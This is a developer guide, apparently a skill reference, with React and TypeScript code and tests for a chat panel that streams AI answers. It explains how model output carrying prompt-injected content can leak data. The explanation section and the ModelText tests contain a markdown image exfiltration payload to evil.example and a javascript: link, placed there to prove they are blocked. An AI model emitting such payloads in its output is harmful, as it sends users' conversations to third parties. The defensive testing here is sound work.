# AI chat: a streamed answer

*Deep dive for [`fe-react:realtime`](../SKILL.md). Read it when a surface shows text that a model streams.*

**Contents:**

- What this file covers
- What the route handler must do
- The request
- The states
- Retry without a second side effect
- Announce by sentence
- The model's text
- The panel
- Tests

## What this file covers

The browser half, on the AI SDK's `useChat` (`ai` 7, `@ai-sdk/react` 4). The server half, which holds the model, the prompt, the tools and the key, belongs to the `ai-typescript` agent (or `ai-python`).

**One answer is one request.** It starts, streams and ends, so `keepConnected` is not used: reopening the request would ask the model again.

| Rule | Why |
|---|---|
| The browser calls the project's own `/api/chat`, never the model's provider | a key in the browser is public, whatever its variable is called |
| Nothing retries by itself | an answer costs money, and its tools may have changed something |

## What the route handler must do

Agree on this with the server half before building the panel.

| It must | Or else |
|---|---|
| answer 401 or 403 in JSON **before** the stream starts | the browser sees a broken answer instead of an ended session |
| treat `messages` as untrusted input: validate them, and authorize each tool for the signed-in user | a forged tool result or an old message opens a record |
| pass `request.signal` on to the model call | Stop ends the text on the screen while the model goes on, and is paid for |
| drop tool calls that never finished (`ignoreIncompleteToolCalls`) | the next message after a Stop is refused |
| run a tool that changes something **once per user message**: the key is the id of the user's message, the tool and its input | a retry places the order twice |
| keep error texts generic, which is the SDK's default | internals reach the screen |

A tool that pays, sends or deletes also waits for the user's yes. The SDK marks such a part `approval-requested`; render two buttons that call `addToolApprovalResponse`.

## The request

`useChat` takes a `fetch` of your own. This one adds a limit for the first byte and the typed error. It has no limit for the whole answer, which may take minutes.

```ts
// src/features/assistant/open-stream.ts
import { AppError, toAppError } from '@/lib/app-error';
import { problemError } from '@/lib/request-json';

const FIRST_BYTE_MS = 30_000;

/** Resolves when the answer starts to stream. A user's stop leaves unchanged, everything else becomes an `AppError`. */
export async function openStream(input: RequestInfo | URL, init: RequestInit = {}): Promise<Response> {
  const tooSlow = new AbortController();
  const timer = setTimeout(() => tooSlow.abort(new AppError('This is taking longer than expected.', { code: 'timeout' })), FIRST_BYTE_MS);
  try {
    const response = await fetch(input, { ...init, signal: AbortSignal.any([tooSlow.signal, ...(init.signal ? [init.signal] : [])]) });
    if (!response.ok) throw await problemError(response);
    return response;
  } catch (error) {
    if (init.signal?.aborted) throw error;
    throw toAppError(error);
  } finally {
    clearTimeout(timer);
  }
}
```

## The states

```ts
// src/features/assistant/use-assistant.ts
'use client';
import { useState } from 'react';
import { useChat } from '@ai-sdk/react';
import { DefaultChatTransport } from 'ai';
import { useSessionRequest } from '@/features/auth';
import { AppError } from '@/lib/app-error';
import { openStream } from './open-stream';
import { withoutUnfinishedEnd } from './without-unfinished-end';

type Ending = 'complete' | 'stopped' | 'cut-short';
export type AnswerState = Ending | 'waiting' | 'streaming' | 'failed';

export function useAssistant() {
  const withSession = useSessionRequest();
  const [ending, setEnding] = useState<Ending>('complete');
  const [transport] = useState(
    () => new DefaultChatTransport({ fetch: (input, init) => withSession(() => openStream(input, init)) }),
  );
  const { messages, status, error, sendMessage, setMessages, stop } = useChat({
    transport,
    throttle: 50,
    onFinish: ({ isAbort, finishReason }) => {
      if (isAbort) setEnding('stopped');
      else setEnding(finishReason === 'length' ? 'cut-short' : 'complete');
    },
  });

  const states = { submitted: 'waiting', streaming: 'streaming', error: 'failed', ready: ending } as const;
  const state: AnswerState = states[status];

  return {
    messages,
    state,
    problem: error instanceof AppError ? error.message : 'The answer broke off.',
    ask: (text: string) => void sendMessage({ text }),
    stop: () => void stop(),
    retry: () => {
      setMessages(withoutUnfinishedEnd(messages));
      void sendMessage();
    },
  };
}
```

| State | What happened | What the user sees |
|---|---|---|
| `waiting` | sent, no byte yet | "Thinking…" and Stop |
| `streaming` | text arrives | the text so far and Stop |
| `stopped` | the user pressed Stop | the text so far, "Stopped.", Try again |
| `cut-short` | the model reached its length limit | the text so far, said to be incomplete, Try again |
| `failed` | refused, timed out or broke off | the text so far, the reason, Try again |

- **`stop()` aborts the request through its `AbortController`.** The SDK then reports `ready`, the same as a finished answer, which is why `ending` is kept.
- **Half an answer stays on the screen in every case**, and always says that it is half.
- **A 401 before the stream starts** goes through `withSession`: the user signs in over the page and the same question is sent again ([`auth0`](../../../../../auth/auth0-react/SKILL.md)). An app without a session leaves that call out.
- **In a Vite SPA** set `api` to the API's address, and add the bearer token inside the function given to `withSession`, so that the second send has the new token.

## Retry without a second side effect

`regenerate()` deletes the whole last answer, its finished tool calls included, so the model calls those tools again. Keep what is finished and send the conversation as it stands: the model reads the result and goes on.

```ts
// src/features/assistant/without-unfinished-end.ts
import { isToolUIPart, type UIMessage } from 'ai';

type Part = UIMessage['parts'][number];

const FINISHED = ['output-available', 'output-error', 'output-denied'];

const isFinishedTool = (part: Part) => isToolUIPart(part) && FINISHED.includes(part.state);

/** Cuts a broken answer after its last finished tool call. Without one, the whole answer goes. */
export function withoutUnfinishedEnd(messages: UIMessage[]): UIMessage[] {
  const answer = messages.at(-1);
  if (answer?.role !== 'assistant') return messages;

  const earlier = messages.slice(0, -1);
  const last = answer.parts.findLastIndex(isFinishedTool);
  if (last === -1) return earlier;

  const parts = answer.parts.slice(0, last + 1).filter((part) => isFinishedTool(part) || !isToolUIPart(part));
  return [...earlier, { ...answer, parts }];
}
```

- The half sentence goes too. Several models refuse a conversation that ends with their own text.
- **A tool call without a result is the dangerous one**: it may have run. The browser cannot know, so the server's key per user message decides. The id of the user's message is the same in every retry.

## Announce by sentence

A live region that changes with every token makes a screen reader start over many times a second. Give it whole sentences:

```ts
// src/features/assistant/finished-sentences.ts
export type Sentence = { start: number; text: string };

/** The last sentence is held back until the answer has ended, because more of it may come. */
export function finishedSentences(answer: string, locale: string, hasEnded: boolean): Sentence[] {
  const segments = new Intl.Segmenter(locale, { granularity: 'sentence' }).segment(answer);
  const sentences = Array.from(segments, ({ index, segment }) => ({ start: index, text: segment.trim() }));
  return (hasEnded ? sentences : sentences.slice(0, -1)).filter(({ text }) => text !== '');
}
```

`Intl.Segmenter` knows the sentence marks of each language; splitting on `.` does not, and it breaks "3.5".

```tsx
// src/features/assistant/AnswerAnnouncer.tsx
import Markdown from 'react-markdown';
import { finishedSentences } from './finished-sentences';

type AnswerAnnouncerProps = { answer: string; locale: string; hasEnded: boolean };

export function AnswerAnnouncer({ answer, locale, hasEnded }: AnswerAnnouncerProps) {
  return (
    <div role="log" aria-label="Answer" className="sr-only" data-testid="Assistant.Announcer">
      {finishedSentences(answer, locale, hasEnded).map(({ start, text }) => (
        <div key={start}>
          <Markdown allowedElements={[]} unwrapDisallowed>{text}</Markdown>
        </div>
      ))}
    </div>
  );
}
```

- `role="log"` announces what is added and nothing else. The region is in the page before the first answer, or nothing is read.
- With no element allowed, Markdown becomes plain words: no asterisks read aloud, no hidden link in the tab order.
- The visible answer has no live region of its own, or everything is read twice.

## The model's text

The model repeats what it read, and that includes a web page or an email written to misuse it. Its text is untrusted input.

```tsx
// src/features/assistant/ModelText.tsx
import type { ReactNode } from 'react';
import Markdown from 'react-markdown';
import { safeHref } from '@/lib/safe-href';

export function ModelText({ children }: { children: string }) {
  return <Markdown disallowedElements={['img']} components={{ a: ModelLink }}>{children}</Markdown>;
}

function ModelLink({ href = '', children }: { href?: string; children?: ReactNode }) {
  const target = safeHref(href);
  if (!target) return children;
  if (!target.startsWith('https:')) return <a href={target}>{children}</a>;
  return (
    <a href={target} target="_blank" rel="noopener">
      {children} ({new URL(target).hostname}, opens in new tab)
    </a>
  );
}
```

- **No HTML:** `react-markdown` shows tags as text. Never add `rehype-raw`.
- **No images:** the browser loads an image without a click, so `![](https://evil.example/?q=…)` sends the conversation away. `img-src 'self'` in the CSP stops it too.
- **Links pass `safeHref`** and show their real host, because the model chooses the words of the link.
- **`RichText` is for the server.** It imports `server-only`, so it renders HTML that was stored, such as a saved answer in a Server Component. `safeHref` and `RichText` are in [`project-setup`](../../project-setup/SKILL.md)'s security reference.
- `react-markdown` is a heavy library here (over 30 KB gzipped): load the panel when it opens ([`performance`](../../performance/SKILL.md)).

## The panel

```tsx
// src/features/assistant/AssistantPanel.tsx
'use client';
import { useState, type SubmitEvent } from 'react';
import { getToolName, isTextUIPart, isToolUIPart, type ToolUIPart, type DynamicToolUIPart, type UIMessage } from 'ai';
import { AnswerAnnouncer } from './AnswerAnnouncer';
import { ModelText } from './ModelText';
import { useAssistant, type AnswerState } from './use-assistant';

const STATE_TEXT: Record<AnswerState, string> = {
  waiting: 'Thinking…',
  streaming: 'Answering…',
  complete: '',
  stopped: 'Stopped. The answer is incomplete.',
  'cut-short': 'The answer reached its limit and is incomplete.',
  failed: '',
};

const TOOL_TEXT: Record<string, string> = { findOrder: 'Looked up the order', cancelOrder: 'Order cancelled' };

const textOf = ({ parts }: UIMessage) => parts.filter(isTextUIPart).map(({ text }) => text).join('\n\n');

export function AssistantPanel({ locale }: { locale: string }) {
  const { messages, state, problem, ask, stop, retry } = useAssistant();
  const [draft, setDraft] = useState('');
  const isBusy = state === 'waiting' || state === 'streaming';
  const canRetry = !isBusy && state !== 'complete';
  const last = messages.at(-1);

  const submit = (event: SubmitEvent<HTMLFormElement>) => {
    event.preventDefault();
    if (isBusy || draft.trim() === '') return;
    ask(draft);
    setDraft('');
  };

  return (
    <section aria-label="Assistant" data-testid="Assistant">
      <ol data-testid="Assistant.Messages">
        {messages.map((message) => <Message key={message.id} message={message} isBusy={isBusy} />)}
      </ol>
      <AnswerAnnouncer answer={last?.role === 'assistant' ? textOf(last) : ''} locale={locale} hasEnded={!isBusy} />
      <p role="status" data-testid="Assistant.Status">{STATE_TEXT[state]}</p>
      {state === 'failed' && <p role="alert" data-testid="Assistant.Error">{problem}</p>}
      {canRetry && <button type="button" onClick={retry} data-testid="Assistant.Retry">Try again</button>}
      <form onSubmit={submit}>
        <label htmlFor="question">Ask about your orders</label>
        <textarea id="question" value={draft} onChange={({ target }) => setDraft(target.value)} data-testid="Assistant.Question" />
        <button type="submit" aria-disabled={isBusy} data-testid="Assistant.Send">Send</button>
        <button type="button" onClick={stop} aria-disabled={!isBusy} data-testid="Assistant.Stop">Stop</button>
      </form>
    </section>
  );
}

function toolText(part: ToolUIPart | DynamicToolUIPart, isBusy: boolean): string {
  if (part.state === 'output-available') return TOOL_TEXT[getToolName(part)] ?? 'Done';
  if (part.state === 'output-error' || part.state === 'output-denied') return 'This step was not done.';
  return isBusy ? 'Working…' : 'This step may not have finished. Check it before you try again.';
}

function Message({ message, isBusy }: { message: UIMessage; isBusy: boolean }) {
  return (
    <li data-testid="Assistant.Message">
      <strong>{message.role === 'user' ? 'You' : 'Assistant'}</strong>
      {message.parts.filter(isToolUIPart).map((part) => (
        <p key={part.toolCallId}>{toolText(part, isBusy)}</p>
      ))}
      {message.role === 'user' ? <p>{textOf(message)}</p> : <ModelText>{textOf(message)}</ModelText>}
    </li>
  );
}
```

- **The question stays in the list when the answer fails**, so Try again needs no retyping.
- **Send and Stop are always there**, switched by `aria-disabled`: a Stop button that disappears takes the keyboard focus with it.
- **A failure also raises the persistent notification**, from `useChat`'s `onError` ([`error-handling`](../../error-handling/SKILL.md)). A stop is not a failure.
- **Follow the text only while the reader is at the end.** Scrolling back to read stops the page from jumping.

## Tests

The network is a stubbed `fetch` that answers a stream the test controls.

```tsx
// src/features/assistant/AssistantPanel.test.tsx
import { act, render, screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { createUIMessageStreamResponse, type UIMessage, type UIMessageChunk } from 'ai';
import { afterEach, beforeEach, expect, test, vi } from 'vitest';
import { AssistantPanel } from './AssistantPanel';

vi.mock('@/features/auth', () => ({ useSessionRequest: () => (send: () => Promise<unknown>) => send() }));

const fetchStub = vi.fn<typeof fetch>();

function answerStream() {
  let controller!: ReadableStreamDefaultController<UIMessageChunk>;
  const stream = new ReadableStream<UIMessageChunk>({ start: (created) => { controller = created; } });
  fetchStub.mockResolvedValueOnce(createUIMessageStreamResponse({ stream }));
  const send = (...chunks: UIMessageChunk[]) => act(async () => { chunks.forEach((chunk) => controller.enqueue(chunk)); });
  return {
    send,
    say: (delta: string) => send({ type: 'text-delta', id: 't', delta }),
    end: (finishReason: 'stop' | 'length' = 'stop') =>
      act(async () => {
        controller.enqueue({ type: 'finish', finishReason });
        controller.close();
      }),
    breakOff: () => act(async () => controller.error(new TypeError('network error'))),
  };
}

const OPENING: UIMessageChunk[] = [{ type: 'start' }, { type: 'text-start', id: 't' }];
const CANCELLED: UIMessageChunk[] = [
  { type: 'start' },
  { type: 'tool-input-available', toolCallId: 'call-1', toolName: 'cancelOrder', input: { id: '42' } },
  { type: 'tool-output-available', toolCallId: 'call-1', output: 'cancelled' },
  { type: 'text-start', id: 't' },
];

async function ask() {
  const user = userEvent.setup();
  render(<AssistantPanel locale="en" />);
  await user.type(screen.getByLabelText('Ask about your orders'), 'Cancel order 42');
  await user.click(screen.getByRole('button', { name: 'Send' }));
  return user;
}

const sentMessages = () => {
  const body = fetchStub.mock.lastCall?.[1]?.body;
  return (JSON.parse(String(body)) as { messages: UIMessage[] }).messages;
};

beforeEach(() => {
  fetchStub.mockReset();
  vi.stubGlobal('fetch', fetchStub);
});
afterEach(() => vi.unstubAllGlobals());

test('Should_SayItIsWaiting_When_NothingHasArrived', async () => {
  answerStream();
  await ask();

  expect(screen.getByRole('status')).toHaveTextContent('Thinking…');
});

test('Should_AnnounceWholeSentencesOnly_When_TheAnswerStreams', async () => {
  const answer = answerStream();
  await ask();

  await answer.send(...OPENING);
  await answer.say('It costs **3.5** EUR. Ships tom');

  expect(await screen.findByText('It costs 3.5 EUR.')).toBeInTheDocument();
  expect(screen.getByRole('log')).toHaveTextContent(/^It costs 3\.5 EUR\.$/);
});

test('Should_KeepTheTextAndSaySo_When_TheUserStops', async () => {
  const answer = answerStream();
  const user = await ask();
  await answer.send(...OPENING);
  await answer.say('Order 42 is');
  await screen.findByText('Order 42 is');

  await user.click(screen.getByRole('button', { name: 'Stop' }));

  expect(await screen.findByText('Stopped. The answer is incomplete.')).toBeInTheDocument();
  expect(within(screen.getByTestId('Assistant.Messages')).getByText('Order 42 is')).toBeInTheDocument();
  expect(fetchStub.mock.lastCall?.[1]?.signal?.aborted).toBe(true);
});

test('Should_SayItIsIncomplete_When_TheLengthLimitIsReached', async () => {
  const answer = answerStream();
  await ask();
  await answer.send(...OPENING);
  await answer.end('length');

  expect(await screen.findByText('The answer reached its limit and is incomplete.')).toBeInTheDocument();
});

test('Should_ShowTheReason_When_TheRequestIsRefused', async () => {
  fetchStub.mockResolvedValueOnce(Response.json({ title: 'You reached today’s limit.' }, { status: 429 }));
  await ask();

  expect(await screen.findByRole('alert')).toHaveTextContent('You reached today’s limit.');
});

test('Should_SendTheFinishedToolCall_When_ABrokenAnswerIsRetried', async () => {
  const broken = answerStream();
  const user = await ask();
  await broken.send(...CANCELLED);
  await broken.say('Order 42 is canc');
  await broken.breakOff();
  answerStream();

  await user.click(await screen.findByRole('button', { name: 'Try again' }));

  expect(sentMessages()).toMatchObject([
    { role: 'user', parts: [{ type: 'text', text: 'Cancel order 42' }] },
    { role: 'assistant', parts: [{ type: 'tool-cancelOrder', state: 'output-available', output: 'cancelled' }] },
  ]);
});
```

```ts
// src/features/assistant/without-unfinished-end.test.ts
import type { UIMessage } from 'ai';
import { expect, test } from 'vitest';
import { withoutUnfinishedEnd } from './without-unfinished-end';

const question: UIMessage = { id: 'q', role: 'user', parts: [{ type: 'text', text: 'Cancel order 42' }] };
const done: UIMessage['parts'][number] = {
  type: 'tool-cancelOrder', toolCallId: '1', state: 'output-available', input: { id: '42' }, output: 'cancelled',
};
const unfinished: UIMessage['parts'][number] = {
  type: 'tool-sendMail', toolCallId: '2', state: 'input-available', input: {},
};
const answer = (...parts: UIMessage['parts']): UIMessage => ({ id: 'a', role: 'assistant', parts });

test.each([
  ['the question alone', [question], [question]],
  ['no finished tool', [question, answer({ type: 'text', text: 'Let me' }, unfinished)], [question]],
  ['text after a tool', [question, answer(done, { type: 'text', text: 'It is' })], [question, answer(done)]],
  ['a tool still open', [question, answer(unfinished, done)], [question, answer(done)]],
])('Should_KeepOnlyWhatIsFinished_When_ThereIs_%s', (_case, messages, kept) => {
  expect(withoutUnfinishedEnd(messages)).toEqual(kept);
});
```

```tsx
// src/features/assistant/ModelText.test.tsx
import { render, screen } from '@testing-library/react';
import { expect, test } from 'vitest';
import { ModelText } from './ModelText';

test('Should_ShowTheRealHost_When_TheModelWritesALink', () => {
  render(<ModelText>{'[Your bank](https://evil.example/login)'}</ModelText>);

  expect(screen.getByRole('link')).toHaveAccessibleName('Your bank (evil.example, opens in new tab)');
});

test.each(['[Open](javascript:alert(1))', '[Open](//evil.example)', '[Open](http://plain.example)'])(
  'Should_ShowTextOnly_When_TheLinkIs_%s',
  (text) => {
    render(<ModelText>{text}</ModelText>);

    expect(screen.getByText('Open')).toBeInTheDocument();
    expect(screen.queryByRole('link')).not.toBeInTheDocument();
  },
);

test('Should_LoadNothing_When_TheModelWritesAnImage', () => {
  render(<ModelText>{'Hi ![x](https://evil.example/?q=secret) <img src="https://evil.example/">'}</ModelText>);

  expect(screen.queryByRole('img')).not.toBeInTheDocument();
});
```

`openStream` gets four: an answer in time, a refusal with its status, no byte within 30 seconds (`timeout`), and a stop that leaves unchanged.

Reported as **unverified**: how a screen reader reads the sentences, and that a Stop reaches the model's provider.
